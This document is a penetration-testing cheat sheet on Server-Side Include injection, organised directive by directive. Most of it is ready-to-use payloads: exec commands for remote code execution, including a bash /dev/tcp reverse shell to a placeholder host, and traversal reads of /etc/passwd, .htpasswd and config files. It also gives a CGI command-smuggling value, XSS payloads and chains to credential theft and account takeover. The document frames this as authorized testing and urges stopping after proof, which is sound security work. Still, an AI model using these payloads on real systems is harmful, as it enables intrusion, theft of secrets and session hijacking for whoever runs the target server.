# SSI Injection — directive-by-directive exploitation

SSI fires at the **origin** web/app server. The prize is **RCE** (`exec cmd`) and arbitrary
**file read** (`include`), with info-leak and XSS as lesser rungs. Legend: `‹…›` placeholder
· `▸` technique · `⚑` gotcha · `★` high-signal.

> Mark `exec cmd` / reverse-shell steps **lab-only** unless the engagement explicitly
> authorizes command execution. Prove the ceiling with `id`/`whoami` or a single file read,
> then stop.

---

## 0. Detection before exploitation (false-positive discipline)

The #1 SSI triage error is reporting a **reflection** as an injection. You must prove the
**parser executed** the directive.

**▸ Benign parse probe ★.** Inject a directive whose output you can recognize but that has
no side effect:
```
<!--#echo var="DATE_LOCAL"-->          → renders a date/time if parsed
<!--#echo var="DOCUMENT_NAME"-->       → renders the current filename
<!--#printenv-->                       → renders an env dump (noisy but unambiguous)
```
- **Interpreted** → the comment is gone from source, replaced by a date / filename / env.
- **Not interpreted** → the literal `<!--#echo var="DATE_LOCAL"-->` stays in the raw HTML
  (reflection only — *not* a finding).

⚑ Read the **raw** response (`curl`/Repeater), never the rendered DOM — the browser hides
HTML comments either way, so rendering can't distinguish the two outcomes.

⚑ A **malformed** directive that throws an SSI error (`[an error occurred while processing
this directive]`, or your `config errmsg`) is *also* positive confirmation — the parser
tried to run it.

**▸ Where SSI input lands.** Any reflected value in a response the SSI handler parses:
filename/title/search params echoed into `.shtml`, stored profile/comment fields rendered on
a server-parsed page, error pages, log viewers, `User-Agent`/`Referer` reflected into a
server-parsed template, upload filenames shown on an SSI page.

---

## 1. `exec` → Remote Command Execution ★ (lab-only unless authorized)

**▸ `exec cmd` — shell command.** Runs via `/bin/sh` with the web server's UID.
```
<!--#exec cmd="id"-->
<!--#exec cmd="uname -a; id; pwd"-->
<!--#exec cmd="cat /etc/passwd"-->
```
PoC ceiling proof (safe): `id` / `whoami` output in the page. Then stop, or (lab only):
```
<!--#exec cmd="bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"-->
```

**▸ `exec cgi` — run a CGI script.** When `cmd` is disabled but a writable/known CGI exists,
or to invoke an interpreter.
```
<!--#exec cgi="/cgi-bin/‹script›"-->
```

⚑ `exec` is blocked by `Options IncludesNOEXEC`, suexec, and many hardened builds. nginx SSI
has **no `exec` at all**. If `exec` is dead, pivot to §2 (`include`) — file read and
SSRF-to-CGI still land.

---

## 2. `include` → file read / LFI / SSRF / RCE-via-CGI ★

Two attributes with very different reach:

**▸ `include virtual` — fetch a URL on the server.** May traverse to other handlers,
**including CGI that runs code**, and to internal-only paths (SSRF-ish within the origin).
```
<!--#include virtual="/etc/passwd"-->                  (if path resolves as a doc)
<!--#include virtual="/secret/config.php"-->           (source disclosure if not executed)
<!--#include virtual="/cgi-bin/stats.cgi?x=;id"-->     (reach/abuse a CGI)
<!--#include virtual="/server-status"-->               (internal-only location leak)
```

**▸ `include file` — include a file by path.** Relative to the current dir; Apache forbids a
leading `/` and `../`, but misconfig/alt handlers often don't.
```
<!--#include file="secret.txt"-->
<!--#include file="../../../../etc/passwd"-->          (if traversal not blocked)
```
⚑ A path that maps to an **executable** handler (PHP, CGI) is *run*, not shown — you get its
output, not its source. To read source, target a path served as a static doc, or use a
wrapper the handler doesn't execute.

**▸ `onerror` controlled failover.** `<!--#include virtual="/x" onerror="/fallback"-->` keeps
the page rendering when probing many paths (file-existence oracle).

---

## 3. `echo` → info leak & XSS

**▸ `echo var` environment leak.** Pull server internals and request context.
```
<!--#echo var="DOCUMENT_URI"-->          <!--#echo var="DOCUMENT_NAME"-->
<!--#echo var="LAST_MODIFIED"-->         <!--#echo var="QUERY_STRING_UNESCAPED"-->
<!--#echo var="HTTP_COOKIE"-->           <!--#echo var="HTTP_USER_AGENT"-->
<!--#echo var="SERVER_SOFTWARE"-->       <!--#echo var="SCRIPT_FILENAME"-->
<!--#echo var="PATH"-->                  <!--#echo var="REMOTE_ADDR"-->
```
⚑ `HTTP_COOKIE` echoed server-side can leak **another process's / HttpOnly** cookie into
page text in some setups — note it.

**▸ `echo ... encoding="none"` → XSS.** Default `encoding="entity"` is safe; `none` is not.
If you control a variable (header, query) and the page uses `encoding="none"`:
```
<!--#echo var="HTTP_USER_AGENT" encoding="none"-->      (then send UA: <svg onload=alert(1)>)
<!--#set var="x" value="<svg onload=alert(1)>"--><!--#echo var="x" encoding="none"-->
```
See `../xss` for weaponizing the resulting script context.

---

## 4. `printenv` → mass leak

**▸ Full environment dump.** One directive, everything.
```
<!--#printenv-->
```
Harvests `HTTP_*` headers, `DOCUMENT_ROOT`, `SCRIPT_FILENAME`, server paths, sometimes
secrets passed via env (`DB_*`, `AWS_*`, API keys). Special chars are entity-encoded, so it's
a *leak*, not XSS. High-signal recon right after the `DATE_LOCAL` confirm.

---

## 5. `set` → staging, reflection, chaining

**▸ Define then echo.** Build a value and reflect it (useful to smuggle a payload past a
filter in pieces, or to craft XSS with `encoding="none"`).
```
<!--#set var="p" value="<svg/onload=alert(document.domain)>"--><!--#echo var="p" encoding="none"-->
```
**▸ Variable composition.** `<!--#set var="u" value="${HTTP_HOST}${REQUEST_URI}"-->` to
assemble values (e.g. an absolute URL for an exfil include).

---

## 6. `config` → error control & recon

**▸ `errmsg` fingerprint.** Set a known error string, then trigger an SSI error → confirms
parsing and distinguishes SSI errors from app errors.
```
<!--#config errmsg="SSIHIT-‹CANARY›"--><!--#include virtual="/nope"-->
```
**▸ `sizefmt`/`timefmt`.** Format control for `fsize`/`flastmod` output (recon polish).
```
<!--#config sizefmt="bytes"--><!--#config timefmt="%Y-%m-%d %H:%M:%S"-->
```

---

## 7. `fsize` / `flastmod` → file-existence oracle & recon

**▸ Probe file presence/age without reading contents.** Great when `include` output is
suppressed but errors differ for present vs absent files.
```
<!--#fsize file="config.php"-->          <!--#fsize virtual="/backup.zip"-->
<!--#flastmod file="index.shtml"-->      <!--#flastmod virtual="/admin/.htpasswd"-->
```
Present → size/date renders. Absent → SSI error. Boolean existence oracle for wordlists.

---

## 8. `if expr` → boolean oracle & expression abuse

**▸ ap_expr conditionals (Apache 2.4).** The `expr` grammar exposes file tests, request
reads, and env — a blind oracle and a recon primitive.
```
<!--#if expr="-f '/etc/passwd'"-->YES<!--#else-->NO<!--#endif-->       (file test)
<!--#if expr="%{REQUEST_METHOD} == 'POST'"-->p<!--#endif-->
<!--#if expr="req('X-Debug') == 'on'"-->...<!--#endif-->
```
⚑ `ap_expr` can read request headers (`req()`), env (`env()`), and do regex — use it as a
no-reflection boolean channel when direct output is scrubbed. Legacy parser
(`SSILegacyExprParser on`) adds `$1..$9` capture + `-A`/`-R` tests.

---

## 9. Chaining SSI

- **SSI → RCE → everything** (`exec cmd`, lab-only): reverse shell, read app secrets, pivot.
  See `../command-injection` for post-exploitation command craft, shell stabilization, and
  output-channel tricks once you have `exec`.
- **SSI → file read → creds → auth bypass:** `include`/`fsize` the app config, `.env`,
  `.htpasswd`, private keys → reuse against the app / SSH.
- **SSI → SSRF:** `include virtual` to internal-only locations / CGI; see `../ssrf` for
  internal-service and metadata targeting once you can make the origin fetch a path.
- **SSI → XSS:** `echo encoding="none"` / stored directive on a page other users view →
  hand off to `../xss` for session/ATO escalation.

---

## 10. False-positive & safety discipline

- Prove **execution** (output substitution / SSI error), not reflection.
- Use `DATE_LOCAL`/`printenv` to confirm; use **one** file read (`/etc/passwd` or app
  config) to prove impact; use `id` to prove RCE — then **stop**.
- Never drop a shell or run destructive commands on a live target without written
  authorization. Keep callbacks on your own host.
